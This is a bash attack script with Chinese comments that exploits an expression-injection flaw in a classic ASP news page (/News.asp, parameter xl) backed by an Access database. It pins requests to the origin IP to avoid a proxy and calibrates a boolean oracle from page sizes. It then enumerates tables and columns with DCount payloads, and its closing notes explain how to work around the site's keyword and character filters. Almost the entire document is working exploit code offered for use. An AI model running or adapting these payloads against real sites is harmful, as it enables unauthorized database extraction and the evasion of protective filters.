#!/usr/bin/env bash
# 经典 ASP 新闻列表页 /News.asp?xl —— Jet/ACE(Access) 表达式注入（分类 id 信道）
#   ① 156/2 活体求值定性  ② 78*Abs(CInt(cond)) 快速双分支布尔 oracle  ③ DCount 库内枚举
# 用法:
#   bash news_list_xl_jet_oracle.sh <HOST> <ORIGIN_IP> [BASE_CAT] [cond]
#   bash news_list_xl_jet_oracle.sh www.example.com 203.0.113.10 78
#   bash news_list_xl_jet_oracle.sh www.example.com 203.0.113.10 78 'DCount("*","news")>0'
# 只读；单发间隔 SLEEP 秒。必须钉 IP 直连（漏 --noproxy 会拿到代理页 = 假阳性）。
set -u
HOST="${1:?usage: $0 <HOST> <ORIGIN_IP> [BASE_CAT] [cond]}"
ORIGIN="${2:?origin ip}"
BASE="${3:-78}"
COND="${4:-}"
UA="${ARTEX_UA:-Mozilla/5.0 (Windows NT 10.0; Win64; x64)}"
SLEEP="${SLEEP:-1.6}"

# get <xl 表达式> -> "code|bytes|time"
get() {
  curl -sk --noproxy '*' --http1.1 --max-time 25 \
       -A "$UA" --resolve "$HOST:443:$ORIGIN" \
       -o /tmp/xl_last.html -w '%{http_code}|%{size_download}|%{time_total}' \
       -G --data-urlencode "xl=$1" "https://$HOST/News.asp"
  sleep "$SLEEP"
}

# 判据：只看 status + 字节数
#   T 真        : 200 且 >=20000B   (≈24.7-24.9KB 列表页)
#   F 假        : 200 且 10000..19999B (≈14.0-14.1KB 另一列表页)
#   N 分类不存在: 200 且 0B（本目标还伴随 ~20s，慢，勿当 oracle）
#   E SQL 错误  : 302（表/列不存在或构造非法）
#   W 其他/WAF  : 63B『非法信息』或约 16KB 固定诱饵页
classify() {
  local code sz rest
  code="${1%%|*}"; rest="${1#*|}"; sz="${rest%%|*}"; sz="${sz:-0}"
  case "$code" in
    301|302|303) echo E; return ;;
  esac
  if [ "$sz" -eq 0 ]; then echo N; return; fi
  if   [ "$sz" -ge 20000 ]; then echo T
  elif [ "$sz" -ge 10000 ]; then echo F
  else echo W; fi
}

oracle() { # oracle "<cond>" -> T/F/N/E/W
  local r
  r=$(get "$BASE*Abs(CInt($1))")
  printf '    %s  %s\n' "$(classify "$r")" "$r" >&2
  classify "$r"
}

echo "== 0. 基线（找一个有内容的分类 id）=="
printf '  xl=%s -> %s\n' "$BASE" "$(get "$BASE")"

echo "== 1. 活体求值定性：新 key 被算成 BASE 即证明服务端算术 =="
for q in "$BASE" "$((BASE*2))/2" "$((BASE*3))/3"; do
  printf '  %-14s -> %s\n' "$q" "$(get "$q")"
done

echo "== 2. 布尔 oracle 校准：xl=BASE*Abs(CInt(cond)) =="
o1=$(oracle "1<2"); o2=$(oracle "1>2")
printf '  1<2 => %s（期望 T）   1>2 => %s（期望 F）\n' "$o1" "$o2"
[ "$o1" = T ] && [ "$o2" = F ] || { echo "[!] oracle 未成立，见 usage 失败排查"; exit 1; }

echo "== 3. 函数自证（Len）=="
printf '  Len("abc")>2 => %s（T）   Len("abc")<2 => %s（F）\n' \
  "$(oracle 'Len("abc")>2')" "$(oracle 'Len("abc")<2')"

echo '== 4. 表存在性 DCount("*","<表>")>0  （真=T  表空=F  不存在=E/302）=='
for t in news Link; do
  printf '  %-24s -> %s\n' "$t" "$(oracle "DCount(\"*\",\"$t\")>0")"
done

echo '== 5. 列存在性 DCount("<列>","news")>0 =='
for c in Title ID Content AddTime; do
  printf '  %-10s -> %s\n' "$c" "$(oracle "DCount(\"$c\",\"news\")>0")"
done

if [ -n "$COND" ]; then
  echo "== 6. 单发条件： $COND =="
  oracle "$COND"
fi

# ---- 备注 ----
# 1) '=' 被应用层整体剥离：比较一律用 < >；单引号/and/or/select/chr( 会被拦成
#    63B『非法信息』或 16KB 固定诱饵页（诱饵页与条件无关，绝不能当成功）。
# 2) 字符串字面量只能用双引号；Access 标识符大小写不敏感，Text Compare 大小写不可分。
# 3) 同一 Expression 换函数前先做 <cond> / Not(<cond>) 双对照，排除“报错=假/真”同形。